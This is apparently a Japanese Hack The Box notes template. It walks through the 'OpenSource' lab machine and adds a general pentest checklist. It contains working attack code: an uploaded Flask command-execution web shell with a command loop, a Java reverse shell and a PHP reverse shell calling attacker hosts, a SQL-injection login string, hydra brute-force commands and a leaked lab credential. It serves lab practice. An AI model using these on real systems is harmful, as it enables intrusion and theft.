# Machine - Templeto

イントロのマシン

　Step0：

　　ターゲットドメインの確定->paper.htb

　Step1：

　　サブドメインの列挙 -> office.paper, chat.office.paper
　　
　Step2：

　　エンドポイントの抽出

　Step3：

　　パラメータの抽出

　Step4：

　　スキャンの開始
　　
## port scan

#ポート80 は #httpd 

```text
nmap -sV -sC -Pn opensource.htb

PORT     STATE    SERVICE VERSION                                                                             
22/tcp   open     ssh     OpenSSH 7.6p1 Ubuntu 4ubuntu0.7 (Ubuntu Linux; protocol 2.0)                        
| ssh-hostkey:                                                                                                
|   2048 1e:59:05:7c:a9:58:c9:23:90:0f:75:23:82:3d:05:5f (RSA)                                                
|   256 48:a8:53:e7:e0:08:aa:1d:96:86:52:bb:88:56:a0:b7 (ECDSA)                                               
|_  256 02:1f:97:9e:3c:8e:7a:1c:7c:af:9d:5a:25:4b:b8:c8 (ED25519)         

80/tcp   open     http    Werkzeug/2.1.2 Python/3.10.3                                                        
| fingerprint-strings:                                                                                        
|   GetRequest:                                                                                               
|     HTTP/1.1 200 OK                                                                                         
|     Server: Werkzeug/2.1.2 Python/3.10.3                                                                    
|     Date: Wed, 24 Aug 2022 03:53:06 GMT                                                                     
|     Content-Type: text/html; charset=utf-8                                                                  
|     Content-Length: 5316                                                                                    
|     Connection: close                                                                                       
|     <html lang="en">                                                                                        
|     <head>                                                                                                  
|     <meta charset="UTF-8">                                                                                  
|     <meta name="viewport" content="width=device-width, initial-scale=1.0">
|     <title>upcloud - Upload files for Free!</title>
|     <script src="/static/vendor/jquery/jquery-3.4.1.min.js"></script>
|     <script src="/static/vendor/popper/popper.min.js"></script>
|     <script src="/static/vendor/bootstrap/js/bootstrap.min.js"></script>
|     <script src="/static/js/ie10-viewport-bug-workaround.js"></script>
|     <link rel="stylesheet" href="/static/vendor/bootstrap/css/bootstrap.css"/>
|     <link rel="stylesheet" href=" /static/vendor/bootstrap/css/bootstrap-grid.css"/>
|     <link rel="stylesheet" href=" /static/vendor/bootstrap/css/bootstrap-reboot.css"/>
|     <link rel=
|   HTTPOptions: 
|     HTTP/1.1 200 OK
|     Server: Werkzeug/2.1.2 Python/3.10.3
|     Date: Wed, 24 Aug 2022 03:53:06 GMT
|     Content-Type: text/html; charset=utf-8
|     Allow: HEAD, OPTIONS, GET
|     Content-Length: 0
|     Connection: close
|   RTSPRequest: 
|     <!DOCTYPE HTML PUBLIC "-//W3C//DTD HTML 4.01//EN" 
|     "http://www.w3.org/TR/html4/strict.dtd">
|     <html>
|     <head>
|     <meta http-equiv="Content-Type" content="text/html;charset=utf-8">
|     <title>Error response</title>
|     </head>
|     <body>
|     <h1>Error response</h1>
|     <p>Error code: 400</p>
|     <p>Message: Bad request version ('RTSP/1.0').</p> 
|     <p>Error code explanation: HTTPStatus.BAD_REQUEST - Bad request syntax or unsupported method.</p>
|     </body>
|_    </html>
|_http-server-header: Werkzeug/2.1.2 Python/3.10.3
|_http-title: upcloud - Upload files for Free!

3000/tcp filtered ppp
```


## Access

80番ポートが開いてるので、ブラウザでアクセスしてみる。
https://opensource.htb/

ページ下部にて、ソースコードをダウンロードできる。
また、試しにファイルをアップロードすることもできる。

nmapの結果から、Werkzeug/2.1.2 を調べると、RCE脆弱性があることがわかる。
https://book.hacktricks.xyz/network-services-pentesting/pentesting-web/werkzeug
https://ctftime.org/writeup/17955

https://opensource.htb/console　にアクセスしてみると、pinコードを要求される。


## ソースコード
ダウンロードしたフォルダの中には.gitフォルダがある。

```
meruneru@[9:56:35]:~/program/ctf/htb/opensource/source% git branch         
  dev
* public
meruneru@[9:56:39]:~/program/ctf/htb/opensource/source% git checkout dev   
Switched to branch 'dev'
meruneru@[9:56:44]:~/program/ctf/htb/opensource/source% git log 
commit c41fedef2ec6df98735c11b2faf1e79ef492a0f3 (HEAD -> dev)
Author: gituser <gituser@local>
Date:   Thu Apr 28 13:47:24 2022 +0200

    ease testing

commit be4da71987bbbc8fae7c961fb2de01ebd0be1997
Author: gituser <gituser@local>
Date:   Thu Apr 28 13:46:54 2022 +0200

    added gitignore

commit a76f8f75f7a4a12b706b0cf9c983796fa1985820
Author: gituser <gituser@local>
Date:   Thu Apr 28 13:46:16 2022 +0200

    updated

commit ee9d9f1ef9156c787d53074493e39ae364cd1e05
Author: gituser <gituser@local>
Date:   Thu Apr 28 13:45:17 2022 +0200

    initial
meruneru@[9:57:18]:~/program/ctf/htb/opensource/source% git diff ee9d9f1ef9156c787d53074493e39ae364cd1e05 a76f8f75f7a4a12b706b0cf9c983796fa1985820
--- /dev/null
+++ b/app/.vscode/settings.json
@@ -0,0 +1,5 @@
+{
+  "python.pythonPath": "/home/dev01/.virtualenvs/flask-app-b5GscEs_/bin/python",
+  "http.proxy": "http://dev01:Soulless_Developer#2022@10.10.10.128:5187/",
+  "http.proxyStrictSSL": false
+}
...
```
http.proxyより、ID: dev01, PW:Soulless_Developerらしい。


##　views.pyを置き換え

コマンドをサーバ上で実行させるため、サーバ上のviews.pyを都合のいいように置き換える。

Flaskを使っているので、Flaskの流儀に沿った方法で実装する。
```
...
import subprocess

@app.route('/uploads/meruneru/<path:path>')
def send_report2(path):
    path = get_file_name(path)
    return send_file(os.path.join(os.getcwd(), "/", path))


@app.route('/cmd/')
def send_cmd():
    command = request.args.get(key='cmd')
    proc = subprocess.Popen(command, stdout=subprocess.PIPE, stderr=subprocess.PIPE, shell=True)
    return proc.communicate()[0]

```

## upload用のスクリプト

SSLを使わないget/postの場合、verify=Falseとすること。

> Requests can also ignore verifying the SSL certificate if you set `verify` to False:
https://requests.readthedocs.io/en/latest/user/advanced/


```
import requests

headers = {
    'Host': 'opensource.htb',
    'User-Agent': 'Mozilla/5.0 (X11; Linux x86_64; rv:78.0) Gecko/20100101 Firefox/78.0',
    'Accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,image/webp,*/*;q=0.8',
    'Accept-Language': 'en-US,en;q=0.5',
    'Accept-Encoding': 'gzip, deflate',
    # 'Content-Type': 'multipart/form-data; boundary=---------------------------16480892445397770684270963246',
    # 'Content-Length': '224',
    'Origin': 'http://opensource.htb',
    'Connection': 'close',
    'Referer': 'http://opensource.htb/upcloud',
    'Upgrade-Insecure-Requests': '1',
}

files = {'file': ('/app/app/views.py', open('views.py', 'rb').read())}
print(files)
print('----')
response = requests.post('http://opensource.htb/upcloud', headers=headers, files=files, verify=False)
print(response.text)
print('----')

while 1:
    cmd = input('$ ')
    print('http://opensource.htb/cmd?cmd=' + cmd)
    print('----')
    response = requests.get('http://opensource.htb/cmd?cmd=' + cmd, verify=False)
    print(response.text)

```


__import__('os').popen('whoami').read();

- private_bits
```
┌──(kali㉿kali)-[~]
└─$ cat /sys/class/net/eth0/address
02:42:ac:11:00:05

>>> print(0x0242ac110005)
2485377892357


-----
┌──(kali㉿kali)-[~]
└─$ cat /proc/sys/kernel/random/boot_id
0859fd53-ef96-4924-8a48-1ba37afb764c
            
$ cat /proc/self/cgroup 
http://opensource.htb/cmd?cmd=cat /proc/self/cgroup 
12:memory:/docker/f21495246fb224b86b44d79d737b662093cd06ab0c48ee6624bf355a57dfaa58
11:devices:/docker/f21495246fb224b86b44d79d737b662093cd06ab0c48ee6624bf355a57dfaa58
10:pids:/docker/f21495246fb224b86b44d79d737b662093cd06ab0c48ee6624bf355a57dfaa58
9:rdma:/
8:hugetlb:/docker/f21495246fb224b86b44d79d737b662093cd06ab0c48ee6624bf355a57dfaa58
7:cpuset:/docker/f21495246fb224b86b44d79d737b662093cd06ab0c48ee6624bf355a57dfaa58
6:perf_event:/docker/f21495246fb224b86b44d79d737b662093cd06ab0c48ee6624bf355a57dfaa58
5:net_cls,net_prio:/docker/f21495246fb224b86b44d79d737b662093cd06ab0c48ee6624bf355a57dfaa58
4:blkio:/docker/f21495246fb224b86b44d79d737b662093cd06ab0c48ee6624bf355a57dfaa58
3:freezer:/docker/f21495246fb224b86b44d79d737b662093cd06ab0c48ee6624bf355a57dfaa58
2:cpu,cpuacct:/docker/f21495246fb224b86b44d79d737b662093cd06ab0c48ee6624bf355a57dfaa58
1:name=systemd:/docker/f21495246fb224b86b44d79d737b662093cd06ab0c48ee6624bf355a57dfaa58
0::/system.slice/snap.docker.dockerd.service
                                                
```

0859fd53-ef96-4924-8a48-1ba37afb764cf21495246fb224b86b44d79d737b662093cd06ab0c48ee6624bf355a57dfaa58
392-729-970






### FTPに繋いでみる。

```text
┌──(kali㉿kali)-[~/htb/Crocodile]
└─$ ftp crocodile.htb                                                         
```

### MySQLに繋いでみる。
```text
$mysql -u root -h 10.129.182.210
```

### RemoteDesctopに繋いでみる。
```text
┌─[htb-meruneru@htb-4ygdk8b8dx]─[~]
└──╼ $xfreerdp /v:10.129.185.113 /cert:ignore /u:Administrator
```

### SMBに繋いでみる。
```text
┌─[htb-meruneru@htb-4ygdk8b8dx]─[~]
└──╼ $smbclient -L 10.129.185.108 
Enter WORKGROUP\htb-meruneru's password: 

	Sharename       Type      Comment
	---------       ----      -------
	ADMIN$          Disk      Remote Admin
	C$              Disk      Default share
	IPC$            IPC       Remote IPC
	WorkShares      Disk     

┌─[✗]─[htb-meruneru@htb-4ygdk8b8dx]─[~]
└──╼ $smbclient  //10.129.185.108/WorkShares
Enter WORKGROUP\htb-meruneru's password: 
Try "help" to get a list of possible commands.
smb: \> 
smb: \> ls
  .                                   D        0  Mon Mar 29 08:22:01 2021
  ..                                  D        0  Mon Mar 29 08:22:01 2021
  Amy.J                               D        0  Mon Mar 29 09:08:24 2021
  James.P                             D        0  Thu Jun  3 08:38:03 2021

smb: \> get Amy.J\worknotes.txt 
getting file \Amy.J\worknotes.txt of size 94 as Amy.J\worknotes.txt (0.3 KiloBytes/sec) (average 0.3 KiloBytes/sec)
smb: \> get James.P\flag.txt 
getting file \James.P\flag.txt of size 32 as James.P\flag.txt (0.1 KiloBytes/sec) (average 0.2 KiloBytes/sec)
smb: \> 

```

### #impacket というpythonライブラリでWindowsにアクセスすることもできることもある。

```text
┌──(kali㉿kali)-[~/tool/impacket]
└─$ psexec.py administrator:@10.129.59.146
                                                       
```

### ブラウザにログインして、ログイン画面でSQL Injectionしてみる。
```text
username: admin '#
password: tekitou
```

### ブラウザにログインして、それっぽいID/PWで試し見る
#hydra で事前に用意したID/Passのそれぞれの組み合わせでログインできないかBruteForceで試す。

```
┌──(kali㉿kali)-[~/htb/markup]
└─$ hydra -L ids.txt -P pass.txt 10.129.95.225 http-post-form "/:username=^USER^&password=^PASS^:Wrong Credentials"
Hydra v9.1 (c) 2020 by van Hauser/THC & David Maciejak - Please do not use in military or secret service organizations, or for illegal purposes (this is non-binding, these *** ignore laws and ethics anyway).

Hydra (https://github.com/vanhauser-thc/thc-hydra) starting at 2021-11-22 09:05:29
[DATA] max 16 tasks per 1 server, overall 16 tasks, 50 login tries (l:5/p:10), ~4 tries per task
[DATA] attacking http-post-form://10.129.95.225:80/:username=^USER^&password=^PASS^:Wrong Credentials
[80][http-post-form] host: 10.129.95.225   login: admin   password: password
1 of 1 target successfully completed, 1 valid password found
Hydra (https://github.com/vanhauser-thc/thc-hydra) finished at 2021-11-22 09:05:35

```

```text
admin:admin
guest:guest
user:user
root:root
administrator:password
```

[The top 10 most common passwords list 2021](https://cybernews.com/best-password-managers/most-common-passwords/) を試し見る。
```text
123456
123456789
qwerty
password
12345
qwerty123
1q2w3e
12345678
111111
1234567890
```

### ソフトバージョンをもとに、github等で脆弱性まとめがないか

### mfsconsole関連で攻撃方法がないか調べてみる。

## Foothold
### Reverse shellを試してみる。
ローカルマシン側で #netcat でリッスンさせる。
```text
//ローカルマシン
$ nc -lnvp 8000
```
[Reverse Shell Cheat Sheet](https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/Methodology%20and%20Resources/Reverse%20Shell%20Cheatsheet.md)  に色々な言語のReverse Shellがあるので、これをサーバ側で実行させる。


```text
String host="10.0.0.1";
int port=8000;
String cmd="/bin/bash";
Process p=new ProcessBuilder(cmd).redirectErrorStream(true).start();Socket s=new Socket(host,port);InputStream pi=p.getInputStream(),pe=p.getErrorStream(), si=s.getInputStream();OutputStream po=p.getOutputStream(),so=s.getOutputStream();while(!s.isClosed()){while(pi.available()>0)so.write(pi.read());while(pe.available()>0)so.write(pe.read());while(si.available()>0)po.write(si.read());so.flush();po.flush();Thread.sleep(50);try {p.exitValue();break;}catch (Exception e){}};p.destroy();s.close();
```


### phpのリバースシェル
#PHP の #Reverseshell は
```/usr/share/webshells/php/php-reverse-shell.php```にあるファイルを使う。

上記ファイルのIP/portを自身のIPと適当なポートにして
アップロードする。

Attacker側でncを使ってリッスンしておいて、下記URLにアクセスして、
リバースシェルを取ることができる。
```http://10.129.41.80/uploads/php-reverse-shell.php```

### 使いやすいシェル

```
python3 -c'import pty;pty.spawn("/bin/bash")'
```

## 管理者権限を取得

### LinPEAS

権限昇格のための情報を収集する #LinPEAS [github](https://github.com/carlospolop/PEASS-ng/tree/master/linPEAS) を実行する。

strapiサーバにはDNSがないので、kaliローカルに置いたファイルをwgetしてもっていく。

```
kali $ wget https://github.com/carlospolop/PEASS-ng/releases/download/refs%2Fpull%2F260%2Fmerge/linpeas.sh

kali $ python3 -m http.server 8000

strapi@horizontall:/tmp$ wget http://10.10.14.3:8000/linpeas.sh
strapi@horizontall:/tmp$ chmod +x linpeas.sh
strapi@horizontall:/tmp$ ./linpeas.sh

```

```
# Output to file
./linpeas.sh -a > /dev/shm/linpeas.txt #Victim
less -r /dev/shm/linpeas.txt #Read with colors
```

### WinPEAS
#WinPEAS というツールをvictim上で実行すると、エスカレーションするための各種情報を表示することができる。
実行結果のうち、赤文字になっている箇所が脆弱性があり、権限昇格できる情報とのこと。

[WinPEASの実行ファイル](https://github.com/carlospolop/PEASS-ng/blob/master/winPEAS/winPEASexe/binaries/x64/Release/winPEASx64.exe)l

[WinPEASの詳細説明](https://book.hacktricks.xyz/windows/windows-local-privilege-escalation)


### viの権限昇格
[viの権限昇格を紹介しているサイト](https://gtfobins.github.io/gtfobins/vi/#sudo)がのっていて、それを実行すると良かった。
[GTFOBins](https://gtfobins.github.io/)というLinuxコマンドの権限バイパスをする手法がまとまっていた。